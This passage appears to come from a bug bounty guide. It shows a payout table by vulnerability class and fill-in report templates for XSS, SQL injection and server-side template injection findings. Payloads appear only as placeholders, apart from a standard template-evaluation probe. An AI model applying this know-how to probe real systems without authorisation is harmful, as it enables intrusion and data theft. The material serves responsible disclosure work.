| Blind SQLi (data extraction) | $1,500 - $8,000 | High |
| SSTI (info disclosure) | $1,000 - $5,000 | Medium-High |
| SSTI (RCE) | $5,000 - $25,000 | Critical |
| CRLF (header injection) | $500 - $3,000 | Medium |
| CRLF (response splitting → XSS) | $1,000 - $5,000 | High |

---

## 7. Report Templates

### XSS Report

```
Title: [Reflected/Stored/DOM] XSS in [parameter/field] on [page]

## Summary
A [type] XSS vulnerability exists in the [parameter] parameter of [endpoint].
User-supplied input is reflected/stored without proper encoding in [HTML/JS/attribute] context.

## Steps to Reproduce
1. Navigate to: [URL]
2. Enter payload: [payload]
3. [For stored: navigate to output page]
4. Observe: JavaScript executes

## Payload
[payload]

## Impact
- Session hijacking via cookie theft
- Account takeover
- Phishing
- Keylogging

## CSP Status
[Current CSP policy, if any, and whether it mitigates]
```

### SQLi Report

```
Title: SQL Injection in [parameter] of [endpoint] ([DB type])

## Summary
An SQL injection vulnerability exists in the [parameter] parameter of
[endpoint], allowing extraction of database contents. The backend uses [DB type].

## Steps to Reproduce
1. Send request to [endpoint] with parameter: [SQLi payload]
2. Observe: [error message / data extraction / time delay]

## Data Extracted (Proof)
- Database version: [version]
- Database name: [name]
- Sample data: [redacted sensitive data]

## Impact
- Full database read access
- [If applicable: write access / RCE]
- Affected data: [types of PII/sensitive data]
```

### SSTI Report

```
Title: Server-Side Template Injection ([Engine]) in [parameter] Leading to RCE

## Summary
An SSTI vulnerability in the [parameter] field allows execution of arbitrary
[language] code on the server. The application uses [template engine] for rendering.

## Steps to Reproduce
1. Submit [detection payload] in [parameter]
2. Observe "49" in response (confirms template evaluation)
3. Submit RCE payload: [payload]
4. Observe command output in response

## Impact
- Remote Code Execution on the application server
- Full server compromise
- Data breach potential
```
